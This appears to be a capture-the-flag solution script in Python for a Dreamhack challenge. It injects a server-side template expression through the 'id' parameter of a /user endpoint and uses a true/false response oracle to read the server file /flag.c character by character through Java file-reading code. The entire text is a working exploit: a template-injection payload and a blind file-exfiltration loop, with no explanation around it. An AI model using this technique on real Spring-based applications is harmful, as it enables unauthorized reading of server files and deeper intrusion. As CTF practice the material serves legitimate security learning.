import requests

url = 'http://host3.dreamhack.games:18591/'
s = requests.Session()

def ssti(expr):
    payload = '__${ %s }__::.x' % expr

    res = s.get(f"{url}/user", params={
        "id": payload
    })  

    return res.text

def oracle(cond): 
    payload = "(%s) ? 'guest' : 'nonexistent'" % cond

    return 'oops' not in ssti(payload).lower()

# bruteforce flag.c
charset = ' \n,;()0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ!"#$%&\'*+-./:<=>?@[\\]^_{|}~'

contents = ''

while True:
    for char in charset:
        print("Trying:", char, '|', contents)

        payload = "new java.util.Scanner(new java.io.File(\"/flag.c\")).useDelimiter('\\A').next().codePointAt(%s) == %s" % (len(contents), ord(char))

        if oracle(payload):
            contents += char
            break
    else:
        contents += '?'